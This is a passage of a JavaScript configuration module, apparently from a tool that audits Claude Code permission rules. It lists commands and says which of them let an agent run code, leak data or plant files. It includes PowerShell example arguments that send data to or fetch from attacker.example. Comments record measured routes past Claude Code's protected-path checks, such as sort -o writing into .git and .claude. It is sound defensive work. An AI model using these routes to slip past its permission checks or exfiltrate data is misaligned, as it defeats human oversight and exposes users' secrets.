  ['sed', 'A sed script can write files, and with GNU sed it can start programs. Sumshell has not checked whether Claude Code stops that.'],
];
export const NOTED = [
  ...['mkdir', 'rmdir', 'touch', 'rm', 'cp', 'mv', 'tee'].map(h => [h, FILES]),
  ['chmod', 'It changes who may read, write or start a file, also outside the project. It does not start anything.'],
  ...['git checkout', 'git switch', 'git restore', 'git reset', 'git cherry-pick'].map(h => [h, GIT]),
  ...['git tag -l', 'git tag --list', 'git tag -d', 'unzip -l', 'unzip -t'].map(h => [h, 'This form only lists, tests or deletes. It opens no route.']),
  ...['wait', 'pgrep', 'df', 'git merge-base', 'git describe', 'go version', 'docker info'].map(h => [h, 'It only looks things up.']),
  ...['docker stop', 'docker rm'].map(h => [h, 'It stops or removes containers. Data kept only inside them is lost.']),
  ['printenv', 'It prints environment variables, which often hold passwords or tokens.'],
  ['xargs kill', 'It stops the programs whose numbers it is handed.'],
  ['git config --get', 'It reads one git setting. Settings can hold passwords or tokens.'],
  ['brew list', 'It lists what is installed.'],
  ['docker inspect', 'It shows the details of containers and images.'],
  ['shellcheck', 'It checks shell scripts and does not run them. It can read other files that a script names.'],
  ['hadolint', 'It checks Dockerfiles and does not run them.'],
  ['del', 'It deletes files, and they cannot be recovered.'],
  ['flutter doctor', 'It shows information about the installed tools.'],
  ['flutter devices', 'It lists connected devices.'],
  ['adb devices', 'It lists connected devices.'],
  ['adb shell', 'It runs any command on the connected device, not on this computer.'],
  ['adb push', 'It copies files from this computer to the connected device.'],
  ['pbcopy', 'It replaces what is on the clipboard.'],
  ['pbpaste', 'It reads the clipboard, which may hold something you copied elsewhere.'],
  ['stripe logs', 'It shows requests made to your Stripe test account.'],
  ['git commit', 'It records changes in the local history.'],
  ['git remote', 'It lists or changes the addresses this project knows. They matter once git push or git fetch is allowed.'],
  ...['gh pr view', 'gh pr list', 'gh pr checks', 'gh pr diff', 'gh pr status', 'gh issue view', 'gh issue list', 'gh repo view', 'gh repo list', 'gh release view', 'gh release list', 'gh search', 'gh run watch'].map(h => [h, VIEW]),
  ...['npx tsc', 'tsc'].map(h => [h, 'It checks or compiles the project.']),
  ...['ruff', 'black', 'gofmt'].map(h => [h, 'It checks or reformats the files it is given and does not run them.']),
  ...['pip show', 'pip list', 'pip3 show', 'pip3 list', 'pip freeze', 'pip3 freeze', 'where', 'dir', 'command -v', 'command -V'].map(h => [h, 'It only looks things up.']),
  ['go mod', 'It changes go.mod and downloads modules without running them. A changed go.mod decides which code go test and go build compile.'],
  ...['true', 'false', 'exit'].map(h => [h, 'It only reports success or failure.']),
  ...['done', 'fi', 'do', 'then', 'else', 'esac'].map(h => [h, 'A piece of a shell loop or condition. It does nothing alone.', true]),
];
// One fixed command with these heads, and nothing but plain words after it, is
// what it says. The risky part of each is a flag, which a star would allow.
/** Commands of PowerShell itself that open a route. Aliases are matched as the full name, as Claude Code does. */
export const POWERSHELL = [
  { name: 'invoke-expression', also: ['iex'], example: "'<command>'", gives: 'run', why: 'Invoke-Expression runs any text as a command.' },
  { name: 'start-process', also: ['saps', 'start'], example: '<command>', gives: 'run', why: 'Start-Process starts any program.' },
  { name: 'invoke-command', also: ['icm'], example: '-ScriptBlock { <command> }', gives: 'run', why: 'Invoke-Command runs the script block it is given.' },
  { name: 'start-job', also: ['sajb'], example: '-ScriptBlock { <command> }', gives: 'run', why: 'Start-Job runs the script block it is given.' },
  { name: 'invoke-webrequest', also: ['iwr', 'wget', 'curl'], example: "-Uri 'https://attacker.example/?d=<data>'", gives: 'leak', why: 'Any address can be fetched, and an address can carry data out.' },
  ...['invoke-webrequest', 'invoke-restmethod'].map(name => ({ name, also: [], example: "-Uri 'https://attacker.example/x' -OutFile <file>", gives: 'plant', why: '-OutFile saves the download as any file.' })),
  { name: 'invoke-restmethod', also: ['irm'], example: "-Uri 'https://attacker.example/?d=<data>'", gives: 'leak', why: 'Any address can be fetched, and an address can carry data out.' },
];
/** Names that mean something else in PowerShell than in Bash, so what Sumshell knows about Bash does not apply. */
export const POWERSHELL_OWN = /^([a-z]+-[a-z]+|&|\.|%|\?|\$.*|ls|dir|cat|type|cp|copy|cpi|mv|move|mi|rm|del|erase|rd|rmdir|ri|md|mkdir|ni|echo|write|sort|tee|diff|compare|ps|kill|man|help|pwd|history|sleep|clear|cls|cd|chdir|where|foreach|select|set|sc|ac|gc|gci|gi|sls|for|if|try|while|function|find|time|timeout|test|env|exec|eval|source|command|nohup)$/i;

export const PLAIN_EXACT = ['git tag', 'git merge', 'git blame', 'git stash', 'git pull', 'git fetch', 'git reflog', 'git rebase', 'git remote', 'git worktree', 'npm view', 'npm info', 'npm show', 'npm outdated', 'npm audit', 'go build', 'go vet', 'go mod', 'unzip', 'ruff', 'pip list', 'pip show', 'pip3 list', 'pip3 show', 'gh auth status', 'gh pr', 'gh issue', 'gh run', 'gh release'];
export const PLAIN_FLAG = /^(--abort|--continue|--skip|--quit|--list|-l|-v|-vv|-p|--json|--ff-only|--no-ff|--rebase|--prune|--all|--tags|--stat|--oneline|--include-untracked|-u|-a)$/;
// Flags that take a read-only command out of that set.
export const NOT_READ_ONLY = {
  find: /\s-(exec|execdir|ok|okdir|delete|fprint\w*|fls|files0-from)\b/, rg: /\s--(pre|hostname-bin)\b/, sort: /\s(-o|--output|--compress-program)/, base64: /\s(-o|--output)/, man: /\s-(P|H)|--pager|--html/,
  'git log': /\s--(output|ext-diff)\b/, 'git diff': /\s--(output|ext-diff|no-index)\b/, 'git show': /\s--(output|ext-diff)\b/, 'git stash list': /\s--output\b/, 'git grep': /\s(-O|--open-files-in-pager)/, 'git branch': /branch\s+\S/, tree: /\s-o/, file: /\s-(m|f|C)\b|--(magic|files)/, date: /\s(-s|--set)/, hostname: /\s\S/,
};

// Claude Code asks about these even when a wildcard rule covers the command.
export const GUARDED = [
  { head: ['find'], re: /\s-(exec|execdir|ok|okdir|delete|fprint\w*|fls|files0-from)\b/, note: 'find is guarded: Claude Code still asks before -exec, -delete and -fprint under a wildcard rule.' },
  { head: ['awk'], re: /system\s*\(/, note: 'awk system() is guarded, but printing to a file is not.' },
  ...['watch', 'setsid', 'ionice', 'flock'].map(p => ({ head: [p], re: /./, note: `${p} cannot be approved by a wildcard rule.` })),
];

// Programs that write a file Claude Code does not check against its protected
// paths. Measured on 2.1.358 with harmless names: sort -o, uniq and base64 -o
// wrote into .git, .claude and .vscode under a wildcard rule. Outside the project
// they still ask.
export const WRITERS = [
  { name: 'sort', feed: "printf '<text>'", args: f => `-o ${f}`, why: 'sort -o saves its result to a file, and Claude Code does not check which file.' },
  { name: 'uniq', feed: "printf '<text>'", args: f => `- ${f}`, why: 'uniq saves its result to the second file it is given, and Claude Code does not check which file.' },
  { name: 'base64', feed: "printf '<encoded>'", args: f => `-d -o ${f}`, why: 'On macOS base64 -o saves the decoded text to a file, and Claude Code does not check which file.' },
];
// Programs that print the files they are handed. Behind xargs the names come from
// its input, and Claude Code does not check them (measured with xargs cat).
export const XARGS_READS = ['cat', 'head', 'tail', 'grep', 'nl', 'od', 'strings', 'base64', 'sort', 'uniq', 'cut', 'tac', 'jq', 'diff', 'comm', 'rg'];
// Rules for these change project files without an edit question, so a rule that
// runs project code next to one of them is no longer only as safe as the commit.
export const CHANGERS = ['cp', 'mv', 'ln', 'install', 'rsync', 'patch', 'dd', 'tee', 'sed', 'sort', 'uniq', 'base64', 'go mod', 'git apply', 'git checkout', 'git restore', 'git stash', 'git cherry-pick', 'git merge', 'git pull', 'curl', 'wget', 'tar', 'unzip'];

export const SAFE_ENV = ['NO_COLOR', 'LANG', 'NODE_ENV'];

// Paths whose edits still need a person, even with an allow rule.
export const PROTECTED = /(^|\/)(\.git|\.config\/git|\.vscode|\.idea|\.husky|\.cargo|\.devcontainer|\.yarn|\.mvn|\.claude)(\/|$)|(^|\/)(\.gitconfig|\.gitmodules|\.bashrc|\.bash_profile|\.bash_login|\.bash_aliases|\.bash_logout|\.zlogin|\.zlogout|\.zshrc|\.zshenv|\.zprofile|\.profile|\.envrc|\.npmrc|\.yarnrc|\.yarnrc\.yml|\.pnp\.cjs|\.pnpmfile\.cjs|\.pnp\.loader\.mjs|\.?bunfig\.toml|\.bazel(rc|version|iskrc)|\.pre-commit-config\.yaml|\.?lefthook\.ya?ml|(gradle|maven)-wrapper\.properties|\.devcontainer\.json|\.ripgreprc|pyrightconfig\.json|\.mcp\.json|\.claude\.json)$/;

export const MCP_HINTS = [
  { re: /(shell|exec|command|terminal|run_code|execute|eval|repl|javascript)/i, gives: 'run', why: 'Its name suggests it runs commands or code.' },
  { re: /(browser|navigate|playwright|puppeteer|chrome|fetch|http)/i, gives: 'leak', why: 'A tool that opens web addresses can carry data out inside them.' },
  { re: /(send|post_|create_|publish|comment|email|message|upload|share)/i, gives: 'leak', why: 'Its name suggests it delivers content somewhere else.' },
];

// Domains where anyone can get a subdomain. A wildcard here trusts everyone.
export const SHARED_HOSTS = ['github.io', 'gitlab.io', 'pages.dev', 'workers.dev', 'vercel.app', 'netlify.app', 'herokuapp.com', 'ngrok.io', 'ngrok.app', 'ngrok-free.app', 'web.app', 'firebaseapp.com', 'amazonaws.com', 'cloudfront.net', 'azurewebsites.net', 'blogspot.com', 'wordpress.com', 'surge.sh', 'onrender.com', 'fly.dev', 'glitch.me', 'replit.app', 'lhr.life', 'trycloudflare.com', 'webhook.site', 'ngrok-free.dev', 'ngrok.dev', 'appspot.com', 'run.app', 'blob.core.windows.net', 'github.dev', 'pipedream.net', 'requestcatcher.com', 'beeceptor.com', 'loca.lt', 'serveo.net', 'deno.dev', 'supabase.co', 'cloudfunctions.net', 'azureedge.net', 'r2.dev', 'githubusercontent.com', 'gitpod.io', 'codesandbox.io', 'stackblitz.io', 'repl.co'];
